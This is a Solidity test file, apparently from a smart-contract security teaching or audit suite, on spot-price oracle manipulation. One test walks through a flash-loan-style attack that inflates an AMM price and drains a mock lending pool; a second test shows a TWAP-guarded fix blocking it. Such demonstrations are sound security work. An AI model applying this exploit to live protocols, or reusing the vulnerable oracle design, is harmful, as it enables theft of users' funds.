// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {MiniTest} from "./utils/MiniTest.sol";
import {MockToken} from "../src/MockToken.sol";
import {SpotAmmPool, VulnerableSpotLending, FixedTwapLending} from "../src/Case10_OracleReserveManipulation.sol";

contract Case10_OracleReserveManipulationTest is MiniTest {
    MockToken internal collToken;
    MockToken internal usdc;
    SpotAmmPool internal amm;

    address internal lp = address(0x201);
    address internal attacker = address(0xBAD);

    function setUp() public {
        collToken = new MockToken("GOV", "GOV");
        usdc = new MockToken("USDC", "USDC");
        amm = new SpotAmmPool(collToken, usdc);

        // Shallow AMM: 100k GOV / 100k USDC -> fair price = $1.00
        collToken.mint(lp, 100_000e6);
        usdc.mint(lp, 100_000e6);
        vm.startPrank(lp);
        collToken.approve(address(amm), 100_000e6);
        usdc.approve(address(amm), 100_000e6);
        amm.seed(100_000e6, 100_000e6);
        vm.stopPrank();
    }

    function test_Exploit_SpotOracleManipulationDrainsLendingPool() public {
        VulnerableSpotLending lending = new VulnerableSpotLending(collToken, usdc, amm);
        usdc.mint(address(lending), 200_000e6); // 200k USDC in lending pool

        // Attacker starts with 50k GOV (fair value = $50k) and 200k flash-borrowed USDC
        uint256 flashUsdc = 200_000e6;
        usdc.mint(attacker, flashUsdc);
        collToken.mint(attacker, 50_000e6);

        vm.startPrank(attacker);
        usdc.approve(address(amm), flashUsdc);
        uint256 boughtGov = amm.swapQuoteForBase(flashUsdc);
        // Spot price jumped from $1 -> $9 per GOV (300k USDC / 33.3k GOV = $9)!

        // Attacker deposits ONLY 30k GOV (fair value $30k) and borrows full 200k USDC at 80% LTV ($216k cap)
        collToken.approve(address(lending), 30_000e6);
        lending.depositCollateral(30_000e6);
        lending.borrow(200_000e6);

        // Unwind AMM manipulation by swapping bought GOV back for ~200k USDC flash loan repayment
        collToken.approve(address(amm), boughtGov);
        uint256 returnedUsdc = amm.swapBaseForQuote(boughtGov);
        vm.stopPrank();

        assertTrue(returnedUsdc + 10 >= flashUsdc, "Flash liquidity recovered within 1 wei rounding");
        assertEq(usdc.balanceOf(address(lending)), 0, "Lending pool completely drained");
        assertGt(
            usdc.balanceOf(attacker),
            flashUsdc + 199_999e6,
            "Attacker drains lending pool after repaying flash liquidity"
        );
    }

    function test_Fix_BoundedTwapOracleRejectsSingleBlockSpike() public {
        FixedTwapLending lending = new FixedTwapLending(collToken, usdc, amm, 1e18);
        usdc.mint(address(lending), 200_000e6);

        uint256 flashUsdc = 200_000e6;
        usdc.mint(attacker, flashUsdc);
        collToken.mint(attacker, 30_000e6);

        vm.startPrank(attacker);
        usdc.approve(address(amm), flashUsdc);
        amm.swapQuoteForBase(flashUsdc);

        collToken.approve(address(lending), 30_000e6);
        lending.depositCollateral(30_000e6);

        vm.expectRevert(FixedTwapLending.SpotDeviationExceedsGuard.selector);
        lending.borrow(200_000e6);
        vm.stopPrank();

        assertEq(usdc.balanceOf(address(lending)), 200_000e6, "Lending pool funds protected");
    }
}
